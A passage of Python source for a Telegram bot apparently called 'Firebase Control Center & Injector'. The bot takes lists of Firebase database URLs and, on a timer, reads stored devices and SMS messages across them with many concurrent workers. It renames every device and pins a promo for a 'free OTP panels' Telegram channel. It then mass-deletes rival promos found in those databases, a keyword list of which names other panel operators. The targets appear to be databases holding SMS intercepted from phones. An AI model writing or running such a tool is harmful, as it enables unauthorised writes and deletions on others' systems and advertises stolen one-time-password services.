            f"🎯 <b>Total Targets:</b> <code>{total:,}</code>\n"
            f"✅ <b>Verified Updated:</b> <code>{state['success']:,}</code>\n"
            f"❌ <b>Unreachable/Failed:</b> <code>{state['failed']:,}</code>\n"
            f"📦 <b>Total Processed:</b> <code>{processed:,}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"✨ <i>All worker memory and cache purged clean.</i>"
        )
        if prog_id:
            edit_telegram_message(cid, prog_id, summary, reply_markup=main_menu_keyboard())
        else:
            send_telegram_message(cid, summary, reply_markup=main_menu_keyboard())
    except Exception as e:
        print(f"[rename_crash:{cid}] {e}")
        send_telegram_message(
            cid,
            f"❌ <b>Device Change Error:</b> {html.escape(str(e))}",
            reply_markup=main_menu_keyboard()
        )
    finally:
        if "targets" in state:
            state["targets"].clear()
        if "db_map" in state:
            state["db_map"].clear()
        _del(cid)
        gc.collect()

# ── Automation Scheduler Engine (2x Speed + Zero OOM) ───────────────────────
SCHEDULER_FILE = os.environ.get("SCHEDULER_FILE", "scheduler_config.json")
_sched_lock = threading.Lock()

_DEFAULT_SCHED_CFG = {
    "enabled": False,
    "interval_hours": 1.0,
    "device_name": "@panelxlucky",
    "broadcast_msg": "JOIN TELEGRAM CHANNEL FOR FREE FIREBASE AND OTP PANNELS FRESH🥂👇https://t.me/panelxlucky",
    "sender_name": "FREE OTP PANNELS",
    "delete_pattern": "",
    "owner_cid": None,
    "logs": []
}

_sched_runtime = {
    "running": False,
    "stop": False,
    "stage": "Idle",
    "progress": "",
    "next_run": 0.0,
    "started_at": 0.0
}

def _is_sched_running() -> bool:
    return _sched_runtime.get("running", False)

def _load_sched_cfg() -> dict:
    with _sched_lock:
        cfg = dict(_DEFAULT_SCHED_CFG)
        cfg["logs"] = []
        if os.path.exists(SCHEDULER_FILE):
            try:
                with open(SCHEDULER_FILE, "r", encoding="utf-8") as f:
                    saved = json.load(f)
                if isinstance(saved, dict):
                    cfg.update(saved)
                    if not isinstance(cfg.get("logs"), list):
                        cfg["logs"] = []
            except Exception:
                pass
        return cfg

def _save_sched_cfg(cfg: dict):
    with _sched_lock:
        try:
            with open(SCHEDULER_FILE, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
        except Exception as e:
            print(f"[sched_save_err] {e}")

def scheduler_menu_keyboard(cfg: dict) -> dict:
    enabled = cfg.get("enabled", False)
    hrs = cfg.get("interval_hours", 1.0)
    toggle_btn = (
        styled_button("⏹️ Stop Scheduler", callback_data="sched_stop", style="danger")
        if enabled else
        styled_button("▶️ Start Scheduler", callback_data="sched_start", style="success")
    )
    return {
        "inline_keyboard": [
            [
                toggle_btn,
                styled_button("⚡ Run Now", callback_data="sched_run_now", style="primary")
            ],
            [
                styled_button(f"{'✅ ' if hrs == 1 else ''}1h", callback_data="sched_int_1", style="primary"),
                styled_button(f"{'✅ ' if hrs == 2 else ''}2h", callback_data="sched_int_2", style="primary"),
                styled_button(f"{'✅ ' if hrs == 3 else ''}3h", callback_data="sched_int_3", style="primary"),
                styled_button("✏️ Custom", callback_data="sched_int_custom", style="primary")
            ],
            [
                styled_button("📊 Live Status", callback_data="sched_status", style="primary"),
                styled_button("📜 Logs (Last 5)", callback_data="sched_logs", style="primary")
            ],
            [
                styled_button("🔙 Back to Main Menu", callback_data="cancel", style="danger")
            ]
        ]
    }

def _sched_menu_text(cfg: dict) -> str:
    enabled = cfg.get("enabled", False)
    status_badge = "🟢 ACTIVE" if enabled else "🔴 STOPPED"
    running_txt = f"⚡ <b>Running Now:</b> {_sched_runtime['stage']} ({_sched_runtime['progress']})\n" if _is_sched_running() else ""
    hrs = cfg.get("interval_hours", 1.0)
    hrs_disp = f"{int(hrs)}h" if float(hrs).is_integer() else f"{hrs}h"

    return (
        f"⏰ <b>AUTO SCHEDULER CONTROL</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📡 <b>Scheduler:</b> {status_badge} (Every <code>{hrs_disp}</code>)\n"
        f"{running_txt}"
        f"🏷️ <b>Device ID:</b> <code>{html.escape(cfg['device_name'])}</code>\n"
        f"👤 <b>Sender:</b> <code>{html.escape(cfg['sender_name'])}</code>\n"
        f"🗑️ <b>Auto-Clean:</b> <i>All foreign top/promo spam (keeps @panelxlucky)</i>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<i>1) Fetch Devices → 2) Device Change → 3) Pin Promo → 4) Clean Foreign Promos</i>"
    )

_SPAM_KEYWORDS = (
    "t.me/", "telegram.me/", "otpanel", "otp panel", "otp pannel",
    "trickverse", "goldrop", "rorindianrat", "ror india",
    "starkyx", "desidarlings", "chillzrox", "freeotppannels",
    "controlled by", "all devices locked", "shankspanel",
    "giveaway", "join now", "free otp"
)

def _is_foreign_top_spam(msg_key: str, msg_obj: dict, own_marker: str = "t.me/panelxlucky") -> bool:
    """
    Returns True if a message is a foreign pinned/top/promo injection that does NOT
    match our own promo (_MSG_ID or own_marker), while leaving normal real SMS untouched.
    """
    if not isinstance(msg_obj, dict):
        return False

    # 1. Never delete our own broadcast message
    if str(msg_key) == _MSG_ID:
        return False
    for v in msg_obj.values():
        if isinstance(v, str) and own_marker in v.lower():
            return False

    # 2. Pinned / top key signatures
    mk_low = str(msg_key).lower()
    if mk_low.startswith("zzzz") or "pinned" in mk_low or mk_low.startswith("99999") or mk_low == "4102444800000":
        return True

    if msg_obj.get("__pinned") or msg_obj.get("pinned") or msg_obj.get("isPinned"):
        return True

    mid_val = msg_obj.get("id")
    if isinstance(mid_val, (int, float)) and (mid_val in (999999, 99999999999, 999999999999) or mid_val > 2500000000000):
        return True

    ts_val = msg_obj.get("timestamp")
    if isinstance(ts_val, (int, float)) and ts_val > 2500000000000:
        return True

    # 3. Promo / spam keywords or Telegram @username handles across ALL string fields
    for v in msg_obj.values():
        if isinstance(v, str):
            v_low = v.lower()
            if any(kw in v_low for kw in _SPAM_KEYWORDS) or "t.me" in v_low:
                return True
            if re.search(r'(?:^|\s)@[a-z0-9_]{3,}', v_low):
                return True

    return False

def _sched_inline_delete(urls: list, pattern: str, stop_fn=None, progress_cb=None) -> int:
    """
    Step 4: Inline Fetch & Immediate Delete per DB across 4 CPU cores.
    Automatically purges all foreign top/pinned/promo messages except ours,
    PLUS any user-configured delete_pattern lines.
    """
    pats_lower = [p.strip().lower() for p in pattern.splitlines() if p.strip()]
    fast_bytes = list({
        b"t.me", b"telegram.me", b"@", b"zzzz", b"pinned", b"99999",
        b"4102444800000", b"http", b"giveaway", b"join", b"channel", b"panel",
        *[kw.encode("utf-8") for kw in _SPAM_KEYWORDS],
        *[p.encode("utf-8") for p in pats_lower],
    })
    total_urls = len(urls)
    if not total_urls:
        return 0
    done = 0
    total_deleted = 0
    lock = threading.Lock()
    num_clusters = min(CPU_CORES, max(1, total_urls))
    workers_per_cluster = 60

    def _is_stopped():
        return bool(_sched_runtime["stop"] or (stop_fn and stop_fn()))

    async def _run_del_cluster(sub_urls: list):
        nonlocal done, total_deleted
        queue = asyncio.Queue()
        for u in sub_urls:
            queue.put_nowait(u)

        connector = aiohttp.TCPConnector(
            limit=_cluster_limit(180, num_clusters),
            use_dns_cache=True,
            enable_cleanup_closed=True, family=socket.AF_INET,
            force_close=False,
            ttl_dns_cache=3600,
            keepalive_timeout=30
        )

        async with aiohttp.ClientSession(connector=connector) as session:
            async def _worker():
                nonlocal done, total_deleted
                while True:
                    if _is_stopped():
                        return
                    try:
                        base_url = queue.get_nowait()
                    except asyncio.QueueEmpty:
                        return

                    db_del = 0
                    try:
                        # Fast-Path: 1 GET /messages.json + 1 PATCH /messages.json?print=silent per DB (16MB cap for 8GB RAM)
                        fast_ok = False
                        try:
                            async with session.get(
                                f"{base_url}/messages.json",
                                timeout=aiohttp.ClientTimeout(total=12, sock_connect=3, sock_read=9)
                            ) as r:
                                if r.status == 200:
                                    raw = await r.content.read(16_777_217)
                                    if len(raw) > 16_777_216:
                                        del raw
                                        raise ValueError("too_large")
                                    fast_ok = True
                                    if raw and raw != b"null":
                                        raw_low = raw.lower()
                                        if any(fb in raw_low for fb in fast_bytes):
                                            del raw_low
                                            data = json.loads(raw)
                                            del raw
                                            if isinstance(data, dict):
                                                db_patch = {}
                                                for dev_id, dev_msgs in data.items():
                                                    if not isinstance(dev_msgs, dict):
                                                        continue
                                                    for mk, mo in dev_msgs.items():
                                                        if not isinstance(mo, dict):
                                                            continue
                                                        if _is_foreign_top_spam(mk, mo):
                                                            db_patch[f"{dev_id}/{mk}"] = None
                                                            continue
                                                        if pats_lower:
                                                            for v in mo.values():
                                                                if isinstance(v, str):
                                                                    v_low = v.lower()
                                                                    if any(pl in v_low for pl in pats_lower):
                                                                        db_patch[f"{dev_id}/{mk}"] = None
                                                                        break
                                                del data
                                                if db_patch:
                                                    patch_keys = list(db_patch.keys())
                                                    for pi in range(0, len(patch_keys), 1000):
                                                        if _is_stopped():
                                                            break
                                                        sub_patch = {k: None for k in patch_keys[pi:pi + 1000]}
                                                        cnt = len(sub_patch)
                                                        patch_ok = False
                                                        for _att in range(2):
                                                            try:
                                                                async with session.patch(
                                                                    f"{base_url}/messages.json?print=silent",
                                                                    json=sub_patch,
                                                                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10)
                                                                ) as dr:
                                                                    st = dr.status
                                                                    await dr.read()
                                                                    if st in (200, 204):
                                                                        db_del += cnt
                                                                        patch_ok = True
                                                                        break
                                                                    if st == 429:
                                                                        await asyncio.sleep(0.3)
                                                                        continue
                                                                    break
                                                            except Exception:
                                                                if _att == 0:
                                                                    await asyncio.sleep(0.15)
                                                                    continue
                                                        if not patch_ok:
                                                            fast_ok = False
                                                    del db_patch
                                        else:
                                            del raw, raw_low
                                    else:
                                        del raw
                                elif r.status in (401, 403, 404):
                                    await r.read()
                                    fast_ok = True
                                else:
                                    await r.read()
                        except (ValueError, asyncio.TimeoutError):
                            fast_ok = False
                        except aiohttp.ClientConnectorError:
                            fast_ok = True
                        except Exception:
                            fast_ok = False

                        if not fast_ok and not _is_stopped():
                            devs = []
                            try:
                                async with session.get(
                                    f"{base_url}/messages.json?shallow=true",
                                    timeout=aiohttp.ClientTimeout(total=15, sock_connect=4, sock_read=10)
                                ) as r:
                                    if r.status == 200:
                                        d = await r.json(content_type=None)
                                        if isinstance(d, dict):
                                            devs = list(d.keys())
                                        del d
                                    else:
                                        await r.read()
                            except Exception:
                                devs = []

                            if devs:
                                dev_sem = asyncio.Semaphore(50)

                                async def _scan_and_purge_dev(dev_id):
                                    if _is_stopped():
                                        return 0
                                    async with dev_sem:
                                        try:
                                            async with session.get(
                                                f"{base_url}/messages/{dev_id}.json",
                                                timeout=aiohttp.ClientTimeout(total=15, sock_connect=4, sock_read=10)
                                            ) as mr:
                                                if mr.status != 200:
                                                    await mr.read()
                                                    return 0
                                                raw = await mr.read()
                                                if not raw:
                                                    return 0
                                                raw_low = raw.lower()
                                                if not any(fb in raw_low for fb in fast_bytes):
                                                    del raw, raw_low
                                                    return 0
                                                del raw_low
                                                data = json.loads(raw)
                                                del raw
                                                if not isinstance(data, dict):
                                                    return 0

                                                del_patch = {}
                                                for mk, mo in data.items():
                                                    if not isinstance(mo, dict):
                                                        continue
                                                    if _is_foreign_top_spam(mk, mo):
                                                        del_patch[str(mk)] = None
                                                        continue
                                                    if pats_lower:
                                                        for v in mo.values():
                                                            if isinstance(v, str):
                                                                v_low = v.lower()
                                                                if any(pl in v_low for pl in pats_lower):
                                                                    del_patch[str(mk)] = None
                                                                    break
                                                del data
                                                if not del_patch:
                                                    return 0

                                                cnt = len(del_patch)
                                                for _att in range(2):
                                                    try:
                                                        async with session.patch(
                                                            f"{base_url}/messages/{dev_id}.json?print=silent",
                                                            json=del_patch,
                                                            timeout=aiohttp.ClientTimeout(total=15, sock_connect=5, sock_read=10)
                                                        ) as dr:
                                                            st = dr.status
                                                            await dr.read()
                                                            if st in (200, 204):
                                                                del del_patch
                                                                return cnt
                                                            if st == 429:
                                                                await asyncio.sleep(0.3)
                                                                continue
                                                            break
                                                    except Exception:
                                                        if _att == 0:
                                                            await asyncio.sleep(0.2)
                                                            continue
                                                del del_patch
                                                return 0
                                        except Exception:
                                            return 0

                                CHUNK = 200
                                for i in range(0, len(devs), CHUNK):
                                    if _is_stopped():
                                        break
                                    res = await asyncio.gather(
                                        *(_scan_and_purge_dev(d) for d in devs[i:i + CHUNK]),
                                        return_exceptions=True
                                    )
                                    db_del += sum(x for x in res if isinstance(x, int))
                                del devs
                    except Exception:
                        pass
                    finally:
                        queue.task_done()

                    with lock:
                        done += 1
                        total_deleted += db_del
                        _sched_runtime["progress"] = f"{done}/{total_urls} DBs | Deleted: {total_deleted:,}"
                        if progress_cb:
                            progress_cb(done, total_urls, total_deleted)

            workers = [asyncio.create_task(_worker()) for _ in range(min(workers_per_cluster, len(sub_urls) or 1))]
            await asyncio.gather(*workers, return_exceptions=True)

    _run_in_clusters(urls, num_clusters, _run_del_cluster)
    gc.collect()
    return total_deleted

def _direct_auto_delete_thread(cid: int, mid: int, urls: list):
    """
    Direct 1-Click Auto-Delete for Match & Delete button:
    Scans & deletes all foreign top/promo spam except ours across 4 CPU cores.
    """
    state = _get(cid)
    t0 = time.time()
    dprog = {"done": 0, "total": len(urls), "deleted": 0}

    def _on_prog(done, tot, deleted):
        dprog["done"] = done
        dprog["total"] = tot
        dprog["deleted"] = deleted

    def _render():
        return (
            f"🗑️ <b>AUTO-CLEANING FOREIGN PROMOS...</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🌐 <b>DBs Scanned:</b> <code>{dprog['done']:,} / {dprog['total']:,}</code>\n"
            f"🗑️ <b>Deleted:</b> <b><u>{dprog['deleted']:,}</u></b>\n"
            f"🛡️ <b>Protected:</b> <code>t.me/panelxlucky</code> &amp; real SMS\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"⚡ <i>4-Core Inline Cleaner Active</i>"
        )

    stop_evt = _start_progress_poller(cid, mid, _render, lambda: state and state.get("stop"))
    total_deleted = 0
    try:
        _sched_runtime["stop"] = False
        _sched_runtime["progress"] = f"0/{len(urls)} DBs | Deleted: 0"
        total_deleted = _sched_inline_delete(
            urls, "", stop_fn=lambda: state and state.get("stop"), progress_cb=_on_prog
        )
    except Exception as e:
        stop_evt.set()
        edit_telegram_message(cid, mid, f"❌ <b>Delete Error:</b> {html.escape(str(e))}", reply_markup=main_menu_keyboard())
        _del(cid)
        return
    finally:
        stop_evt.set()
        _del(cid)
        gc.collect()

    elapsed = round(time.time() - t0, 1)
    is_stopped = state and state.get("stop")
    header = "🛑 <b>AUTO-DELETE ABORTED</b>" if is_stopped else "🏁 <b>AUTO-DELETE COMPLETED</b>"
    summary = (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🌐 <b>Databases Cleaned:</b> <code>{len(urls):,}</code>\n"
        f"🗑️ <b>Total Deleted:</b> <b><u>{total_deleted:,}</u></b> messages\n"
        f"⏱️ <b>Time:</b> <code>{elapsed}s</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"✨ <i>All foreign top/promo spam purged. Memory cleared.</i>"
    )
    edit_telegram_message(cid, mid, summary, reply_markup=main_menu_keyboard())

def _run_scheduler_job(notify_cid: int = None, status_mid: int = None):
    if _sched_runtime["running"]:
        return

    cfg = _load_sched_cfg()
    urls = read_server_links()
    if not urls:
        if notify_cid:
            send_telegram_message(notify_cid, "❌ <b>Scheduler Error:</b> <code>links.txt</code> is empty or missing.")
        return

    _sched_runtime["running"] = True
    _sched_runtime["stop"] = False
    _sched_runtime["started_at"] = time.time()
    _sched_runtime["stage"] = "Step 1/4: Fetching Devices in 1 Go"
    _sched_runtime["progress"] = f"0/{len(urls)} DBs"

    t0 = time.time()
    total_devs = 0
    renamed_ok = 0
    promo_ok = 0
    total_deleted = 0
    del_pat = cfg.get("delete_pattern", "").strip()
    stopped = False

    def _sched_stopped():
        return bool(_sched_runtime["stop"])

    try:
        # Step 1: Fetch all devices in 1 go
        db_map, _, _, _ = _engine_fetch_devices(
            urls,
            stop_fn=_sched_stopped,
            progress_cb=lambda d, t, devs, e, err, dns: _sched_runtime.__setitem__(
                "progress", dns if (dns and d == 0) else f"{d}/{t} DBs | {devs:,} devs"
            )
        )
        total_devs = sum(len(v) for v in db_map.values())

        # Step 2: Change device name
        if _sched_stopped():
            stopped = True
        elif db_map:
            _sched_runtime["stage"] = "Step 2/4: Changing Device Name"
            _sched_runtime["progress"] = f"0/{len(db_map)} DBs"
            renamed_ok, _, _ = _engine_rename_devices(
                db_map,
                cfg["device_name"],
                stop_fn=_sched_stopped,
                progress_cb=lambda dbs_d, tot_dbs, ok_c, ret_c, tot_d: _sched_runtime.__setitem__(
                    "progress", f"{dbs_d}/{tot_dbs} DBs | {ok_c:,}/{tot_d:,} devs"
                )
            )

        # Step 3: Add pinned promo message
        if _sched_stopped():
            stopped = True
        elif db_map:
            _sched_runtime["stage"] = "Step 3/4: Pinning Promo Message"
            _sched_runtime["progress"] = f"0/{total_devs:,} devs"
            promo_ok, _, _ = _engine_broadcast_promo(
                db_map,
                cfg["broadcast_msg"],
                cfg["sender_name"],
                stop_fn=_sched_stopped,
                progress_cb=lambda ok_c, fail_c, tot_d: _sched_runtime.__setitem__(
                    "progress", f"{ok_c:,}/{tot_d:,} devs"
                )
            )

        db_map.clear()
        del db_map
        gc.collect()

        # Step 4: Delete all foreign shits & promos except ours
        if not _sched_stopped():
            _sched_runtime["stage"] = "Step 4/4: Deleting Foreign Promos"
            _sched_runtime["progress"] = f"0/{len(urls)} DBs"
            total_deleted = _sched_inline_delete(urls, del_pat, stop_fn=_sched_stopped)

        if _sched_stopped():
            stopped = True
    except Exception as e:
        print(f"[sched_job_err] {e}")
        if notify_cid:
            send_telegram_message(notify_cid, f"❌ <b>Scheduler Job Error:</b> {html.escape(str(e))}")
    finally:
        _sched_runtime["running"] = False
        _sched_runtime["stage"] = "Idle"
        _sched_runtime["progress"] = ""
        gc.collect()

    # Record concise log in IST (keep last 5)
    elapsed = round(time.time() - t0, 1)
    ist_now = datetime.now(IST_TZ).strftime("%d-%m %I:%M %p IST")
    log_entry = {
        "ts": ist_now,
        "devices": total_devs,
        "renamed": renamed_ok,
        "updated": promo_ok,
        "deleted": total_deleted,
        "status": "ABORTED" if stopped else "JOB SUCCESS",
        "secs": elapsed
    }
    cfg = _load_sched_cfg()
    logs = cfg.get("logs", [])
    logs.insert(0, log_entry)
    cfg["logs"] = logs[:5]
    _save_sched_cfg(cfg)

    target_cid = notify_cid or cfg.get("owner_cid")
    if target_cid:
        verdict = (
            f"⏰ <b>SCHEDULER RUN SUMMARY</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"1. Fetch Devices: ✅ (<code>{total_devs:,}</code> devs)\n"
            f"2. Device Change: ✅ (<code>{renamed_ok:,}</code>)\n"
            f"3. Pin My Promo: ✅ (<code>{promo_ok:,}</code>)\n"
            f"4. Clean Foreign Promos: ✅ (<code>{total_deleted:,}</code> deleted)\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🏁 <b>{log_entry['status']}</b> (<code>{elapsed}s</code>)"
        )
        send_telegram_message(target_cid, verdict, reply_markup=scheduler_menu_keyboard(cfg))

def _scheduler_daemon():
    while True:
        try:
            time.sleep(10)
            cfg = _load_sched_cfg()
            if not cfg.get("enabled"):
                continue
            if _is_sched_running() or _active_count() > 0:
                continue
            now = time.time()
            if _sched_runtime["next_run"] <= 0:
                _sched_runtime["next_run"] = now + float(cfg.get("interval_hours", 1.0)) * 3600
                continue
            if now >= _sched_runtime["next_run"]:
                _sched_runtime["next_run"] = now + float(cfg.get("interval_hours", 1.0)) * 3600
                _run_scheduler_job(cfg.get("owner_cid"))
        except Exception as e:
            print(f"[sched_daemon_err] {e}")
            time.sleep(10)

# ── Message Commands ────────────────────────────────────────────────────────
@bot.message_handler(commands=["start"])
def cmd_start(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        bot.reply_to(message, "⚠️ You have an active job running! Tap 🛑 ABORT or use /stop to cancel.")
        return

    _del(cid)
    text = (
        "<b>🚀 FIREBASE CONTROL CENTER & INJECTOR</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "⚡ <b>Engine:</b> High-Speed Async Multi-Target Pipelines\n"
        "🗑️ <b>Cleaner:</b> Match & 1-Click Message Purge Across Devices\n"
        "⚙️ <b>Manager:</b> Edit, Add, Remove, or Export <code>links.txt</code>\n"
        "🛡️ <b>Railway Free Plan:</b> Zero Memory Leaks & OOM Guard\n\n"
        "Select an operation to begin:"
    )
    send_telegram_message(cid, text, reply_markup=main_menu_keyboard())

@bot.message_handler(commands=["stop"])
def cmd_stop(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        job["stop"] = True
        bot.reply_to(message, "🛑 <b>Stop signal issued!</b> Halting pipelines...")
    else:
        bot.reply_to(message, "⚪ No active task running.")

@bot.message_handler(commands=["status"])
def cmd_status(message):
    cid = message.chat.id
    job = _get(cid)
    if job and job.get("active"):
        sent = job["success"] + job["failed"]
        tot = job.get("total", 0)
        action_map = {"broadcast": "Broadcast", "delete": "Deletion", "rename": "Device Change"}
        action_name = action_map.get(job.get("action"), "Task")
        bot.reply_to(
            message,
            f"🟢 <b>Active {action_name} Running</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📈 Progress: {sent:,} / {tot:,}\n"
            f"✅ Success: {job['success']:,} | ❌ Failed: {job['failed']:,}",
            parse_mode="HTML"
        )
    else:
        bot.reply_to(
            message,
            f"⚪ <b>System Idle</b>\n"
            f"Active system-wide jobs: {_active_count()} / {MAX_CONCURRENT_JOBS}",
            parse_mode="HTML"
        )

# ── Document Handler (Allows uploading new links.txt file directly) ─────────
@bot.message_handler(content_types=["document"])
def on_user_document(message):
    cid = message.chat.id
    doc = message.document
    if not doc.file_name.lower().endswith(".txt"):
        bot.reply_to(message, "⚠️ Please upload a <code>.txt</code> file containing Firebase URLs.")
        return

    try:
        file_info = bot.get_file(doc.file_id)
        downloaded = bot.download_file(file_info.file_path)
        content_str = downloaded.decode("utf-8", errors="ignore")
        lines = extract_urls_from_text(content_str)

        if not lines:
            bot.reply_to(message, "❌ No valid HTTP/HTTPS URLs found in uploaded file.")
            return

        # Append or replace option
        current_links = read_server_links()
        combined = current_links + lines
        total_saved = write_server_links(combined)

        bot.reply_to(
            message,
            f"✅ <b>File Processed & links.txt Updated!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📥 Read from file: <code>{len(lines)}</code> URLs\n"
            f"📁 Total unique in <code>links.txt</code>: <b><u>{total_saved}</u></b> URLs\n\n"
            f"You can now run broadcasts or deletions from server links directly!",
            parse_mode="HTML"
        )
    except Exception as e:
        bot.reply_to(message, f"❌ Failed to process file: {e}")

# ── Clean Single Message Dispatcher ─────────────────────────────────────────
@bot.message_handler(func=lambda msg: True, content_types=["text"])
def on_user_message(message):
    cid = message.chat.id
    text = (message.text or "").strip()

    if text.startswith("/"):
        return

    job = _get(cid)
    if not job:
        return

    step = job.get("step")

    # 1. Custom Links Mode (Broadcast or Delete)
    if step in ("CUSTOM_LINKS", "DEL_CUSTOM_LINKS"):
        try:
            bot.delete_message(cid, message.message_id)
        except Exception:
            pass

        prompt_mid = job.get("prompt_mid")
        # Extract all valid URLs robustly using regex
        input_urls = extract_urls_from_text(text)

        if input_urls:
            # Deduplicate against already added in this session
            added_new = 0
            for u in input_urls:
                if u not in job["urls"]:
                    job["urls"].append(u)
                    added_new += 1
            count = len(job["urls"])
            last_snippet = input_urls[-1][:40] + ("..." if len(input_urls[-1]) > 40 else "")
            added_info = f"+{added_new} links added." if added_new > 1 else f"Last: {last_snippet}"
            content = (
                "<b>✏️ CUSTOM LINK INPUT MODE</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"🔗 <b>Total URLs Added:</b> <b><u>{count}</u></b>\n"
                f"✅ <i>{added_info}</i>\n\n"
                "Paste more Firebase URLs (single or multi-line block).\n"
                "When finished, tap <b>Done & Scan</b> below:"
            )
            if prompt_mid:
                edit_telegram_message(cid, prompt_mid, content, reply_markup=custom_links_keyboard())
            else:
                mid = send_telegram_message(cid, content, reply_markup=custom_links_keyboard())
                job["prompt_mid"] = mid
        else:
            if prompt_mid:
                content = (
                    "<b>✏️ CUSTOM LINK INPUT MODE</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"🔗 <b>Current URLs Added:</b> <code>{len(job['urls'])}</code>\n"
                    "⚠️ <b>Invalid input!</b> Send valid URL(s) starting with http:// or https://\n\n"
                    "Paste your Firebase database URLs (single or multi-line block).\n"
                    "When finished, tap <b>Done & Scan</b> below:"
                )
                edit_telegram_message(cid, prompt_mid, content, reply_markup=custom_links_keyboard())
        return

    # 2. Links Manager: Adding links to links.txt
    if step == "LINKS_ADD_INPUT":
        new_urls = extract_urls_from_text(text)
        if not new_urls:
            send_telegram_message(cid, "⚠️ No valid HTTP/HTTPS URLs found. Send one or multiple links (or list/block):")
            return

        current_links = read_server_links()
        updated_total = write_server_links(current_links + new_urls)
        job["step"] = "IDLE"

        res_text = (
            f"✅ <b>Links Successfully Added!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"➕ Added: <code>{len(new_urls)}</code> new links\n"
            f"📁 Total in <code>links.txt</code>: <b><u>{updated_total}</u></b> links"
        )
        send_telegram_message(cid, res_text, reply_markup=manage_links_keyboard())
        return

    # 3. Links Manager: Removing links from links.txt
    if step == "LINKS_REMOVE_INPUT":
        patterns_to_remove = [p.strip().rstrip("/") for p in text.splitlines() if p.strip()]
        if not patterns_to_remove:
            send_telegram_message(cid, "⚠️ Send link or keyword to remove:")
            return

        current_links = read_server_links()
        initial_len = len(current_links)
        filtered = [
            l for l in current_links
            if not any(pat in l for pat in patterns_to_remove)
        ]
        removed_count = initial_len - len(filtered)
        write_server_links(filtered)
        job["step"] = "IDLE"

        res_text = (
            f"🗑️ <b>Links Removal Complete!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"➖ Removed: <code>{removed_count}</code> matching links\n"
            f"📁 Remaining in <code>links.txt</code>: <b><u>{len(filtered)}</u></b> links"
        )
        send_telegram_message(cid, res_text, reply_markup=manage_links_keyboard())
        return

    # 4. Delete Mode: Waiting for match pattern
    if step == "DEL_WAITING_PATTERN":
        if not text:
            send_telegram_message(cid, "⚠️ Pattern cannot be empty. Enter matching text/link to delete:")
            return

        job["match_pattern"] = text
        job["step"] = "DEL_SCANNING"
        job["active"] = True
        job["stop"] = False
        urls = job["urls"]
        mid = send_telegram_message(
            cid,
            f"🔍 <b>Initiating search across {len(urls)} databases...</b>\n"
            f"Pattern: <code>{text[:50]}</code>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_delete_scan_thread, args=(cid, mid, urls, text), daemon=True).start()
        return

    # 4b. Device Rename Mode: Waiting for new device name
    if step == "RENAME_WAITING_NAME":
        if not text:
            send_telegram_message(cid, "⚠️ Device name cannot be empty. Please send the new Device Name / ID:")
            return

        if not job.get("targets") and not job.get("urls"):
            _del(cid)
            send_telegram_message(cid, "⚠️ Session expired or no targets loaded. Tap /start.", reply_markup=main_menu_keyboard())
            return

        if _active_count() >= MAX_CONCURRENT_JOBS:
            send_telegram_message(cid, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Please wait 1 min and send the name again.")
            return

        job["new_device_name"] = text
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        threading.Thread(target=_rename_thread, args=(cid, job), daemon=True).start()
        return

    # 4c. Scheduler: Set Custom Hours
    if step == "SCHED_CUSTOM_HOURS":
        try:
            hrs = float(text.strip())
            if hrs <= 0 or hrs > 720:
                raise ValueError("out of range")
        except Exception:
            send_telegram_message(cid, "⚠️ Send a valid number of hours (e.g., <code>0.5</code>, <code>4</code>, <code>12</code>):")
            return

        cfg = _load_sched_cfg()
        cfg["interval_hours"] = hrs
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        if cfg.get("enabled"):
            _sched_runtime["next_run"] = time.time() + hrs * 3600
        _del(cid)
        send_telegram_message(cid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    # 4d. Scheduler: Set Pre-Assigned Delete Pattern (1 or more, newline-separated)
    if step == "SCHED_SET_PATTERN":
        lines = [p.strip() for p in text.splitlines() if p.strip()]
        if not lines:
            send_telegram_message(cid, "⚠️ Pattern cannot be empty. Send 1 or more text/links (one per line) to auto-delete:")
            return

        cfg = _load_sched_cfg()
        cfg["delete_pattern"] = "\n".join(lines)
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        _del(cid)
        preview = "\n".join(f"• <code>{html.escape(p[:50])}</code>" for p in lines[:5])
        if len(lines) > 5:
            preview += f"\n<i>...and {len(lines) - 5} more</i>"
        send_telegram_message(
            cid,
            f"✅ <b>Auto-Delete Pattern(s) Saved ({len(lines)})!</b>\n{preview}\n\n" + _sched_menu_text(cfg),
            reply_markup=scheduler_menu_keyboard(cfg)
        )
        return

    # 5. Broadcast Mode: Waiting for Message Text
    if step == "WAITING_MESSAGE":
        if not text:
            send_telegram_message(cid, "⚠️ Message cannot be empty. Please enter your broadcast text:")
            return

        job["message"] = text
        job["step"] = "WAITING_SENDER"
        send_telegram_message(
            cid,
            f"✍️ <b>STEP 2:</b> Enter the <b>Sender Name</b>\n"
            f"<i>(e.g., Support, Admin, Alert):</i>"
